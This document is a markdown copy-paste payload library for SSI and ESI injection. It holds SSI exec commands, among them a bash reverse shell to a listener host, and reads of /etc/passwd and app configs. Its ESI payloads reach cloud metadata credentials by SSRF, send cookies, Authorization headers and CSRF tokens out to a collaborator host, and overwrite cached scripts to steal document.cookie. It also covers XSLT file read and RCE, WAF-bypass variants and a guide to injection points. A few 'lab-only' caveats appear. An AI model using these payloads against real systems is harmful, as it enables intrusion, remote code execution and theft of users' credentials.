# Copy-Paste Payload Library — SSI & ESI

Grab-and-go. Replace `‹…›` before sending. `‹COLLAB›` = your own OAST/collaborator host;
`‹YOUR-HOST›`/`‹PORT›` = your listener. Prove the ceiling with the safest payload that scores,
then stop. Mark `exec cmd` / XSLT-RCE **lab-only**.

---

## SSI — detection

```
<!--#echo var="DATE_LOCAL"-->
<!--#echo var="DOCUMENT_NAME"-->
<!--#printenv-->
<!--#config errmsg="SSI-‹CANARY›"--><!--#include virtual="/nope-‹CANARY›"-->
```
nginx subset:
```
<!--# echo var="remote_addr" -->
```

## SSI — RCE (lab-only)

```
<!--#exec cmd="id"-->
<!--#exec cmd="uname -a; id; pwd"-->
<!--#exec cmd="bash -c 'bash -i >& /dev/tcp/‹YOUR-HOST›/‹PORT› 0>&1'"-->
<!--#exec cgi="/cgi-bin/‹script›"-->
```

## SSI — file read / LFI / internal reach

```
<!--#include virtual="/etc/passwd"-->
<!--#include virtual="/var/www/app/config.php"-->
<!--#include file="../../../../etc/passwd"-->
<!--#include virtual="/server-status"-->
<!--#include virtual="/cgi-bin/stats.cgi?x=;id"-->
```

## SSI — leak / XSS / oracle

```
<!--#echo var="HTTP_COOKIE"-->
<!--#echo var="SCRIPT_FILENAME"-->
<!--#echo var="HTTP_USER_AGENT" encoding="none"-->        (UA: <svg onload=alert(document.domain)>)
<!--#set var="p" value="<svg/onload=alert(1)>"--><!--#echo var="p" encoding="none"-->
<!--#fsize file="backup.zip"-->
<!--#flastmod virtual="/admin/.htpasswd"-->
<!--#if expr="-f '/etc/shadow'"-->Y<!--#else-->N<!--#endif-->
```

---

## ESI — detection / fingerprint

```
<esi:remove>ESI-OFF-‹CANARY›</esi:remove>
x<!--esi-->y
<esi:vars>$(HTTP_USER_AGENT)</esi:vars>
<esi:include src="http://‹COLLAB›.oast.site/esi-probe"/>
<esi:vars>$(HTTP_HEADER{Cookie})</esi:vars>
```
Force ESI on via header injection:
```
‹injpoint›%0d%0aSurrogate-Control:%20content="ESI/1.0"
```

## ESI — SSRF (include)

```
<esi:include src="http://‹COLLAB›.oast.site/"/>
<esi:include src="http://127.0.0.1:8080/"/>
<esi:include src="http://internal.svc.local/admin"/>
<esi:include src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"/>
<esi:include src="http://‹COLLAB›/x" alt="http://‹COLLAB›/y" onerror="continue"/>
<esi:try><esi:attempt><esi:include src="http://‹COLLAB›/t"/></esi:attempt><esi:except>e</esi:except></esi:try>
# host-allowlist bypass (Fastly/Varnish/nodesi):
<esi:include src="https://allowed-backend/redirect?u=http://169.254.169.254/"/>
# Oracle request_header host spoof (CVE-2019-2438):
<esi:include src="http://‹target›/"><esi:request_header name="Host" value="‹spoof›"/></esi:include>
```

## ESI — XSS (past WAF; Squid/Akamai/Oracle/ATS/NodeJS esi)

```
<esi:vars>$(QUERY_STRING)</esi:vars>                 ?x=<script>alert(document.domain)</script>
<esi:vars>$(QUERY_STRING{q})</esi:vars>
<esi:vars>$(HTTP_USER_AGENT)</esi:vars>              UA: <svg onload=alert(1)>
<esi:include src="http://‹COLLAB›/xss.html"/>        (xss.html body = <script>…</script>)
```

## ESI — cookie / credential exfil (defeats HttpOnly; not ATS)

```
<esi:include src="http://‹COLLAB›/c?$(HTTP_COOKIE)"/>
<esi:vars>$(HTTP_HEADER{Cookie})</esi:vars>
<esi:include src="http://‹COLLAB›/c?$(HTTP_HEADER{Cookie})"/>
<esi:include src="http://‹COLLAB›/h?auth=$(HTTP_HEADER{Authorization})&csrf=$(HTTP_HEADER{X-CSRF-Token})"/>
<esi:assign name="c" value="$(HTTP_COOKIE)"/><esi:include src="http://‹COLLAB›/?$(c)"/>
```

## ESI — inline cache overwrite / choose / eval

```
<esi:inline name="/assets/analytics.js" fetchable="no">new Image().src='//‹COLLAB›/?'+document.cookie</esi:inline>
<esi:choose><esi:when test="$(HTTP_HEADER{X-Internal})=='1'">A</esi:when><esi:otherwise>B</esi:otherwise></esi:choose>
<esi:eval src="http://‹COLLAB›/frag-with-esi"/>
<!--esi <esi:include src="http://‹COLLAB›/"/> -->
```

## ESI + XSLT / XInclude (Akamai/Oracle; RCE lab-only)

```
<esi:include src="http://‹COLLAB›/data.xml" dca="xslt" stylesheet="http://‹COLLAB›/t.xsl"/>
```
`t.xsl` (file read / SSRF):
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:value-of select="unparsed-text('file:///etc/passwd')"/>
    <xsl:value-of select="document('http://169.254.169.254/latest/meta-data/')"/>
  </xsl:template>
</xsl:stylesheet>
```
`t.xsl` (RCE, Xalan-J, lab-only):
```xml
<xsl:value-of xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"
  select="rt:exec(rt:getRuntime(),'id')"/>
```
XInclude in fetched XML:
```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>
```

---

## WAF / filter bypass variants

```
# SSI spacing/quoting
<!--#exec    cmd = 'id' -->
# SSI encoded (decoded by handler)
%3C!--%23exec%20cmd=%22id%22--%3E
# ESI casing / whitespace
<ESI:Include   SRC = "http://‹COLLAB›/" />
# ESI comment smuggling
<!--esi <esi:include src="http://‹COLLAB›/"/> -->
# split across two reflected params (page concatenates)
p1 = <esi:include src="http://‹COLLAB›/        p2 = "/>
p1 = <!--#exec cmd="                            p2 = id"-->
```

---

## Quick field map (where to plant)

- **Reflected:** search/filename/title/`q`/`redirect` params echoed into `.shtml` or an
  ESI-processed page; error pages.
- **Headers:** `User-Agent`, `Referer`, `X-Forwarded-Host/For`, `Origin` reflected into a
  server-parsed or cached page (great for WAF evasion — rulesets often skip header-sourced ESI).
- **Stored:** profile/name/company/comment/support-ticket fields rendered on an SSI/ESI page
  (blind — pair with a collaborator include).
- **ESI via cache key:** params/headers that are unkeyed but reflected → persisted XSS / poison
  (`../web-cache`).
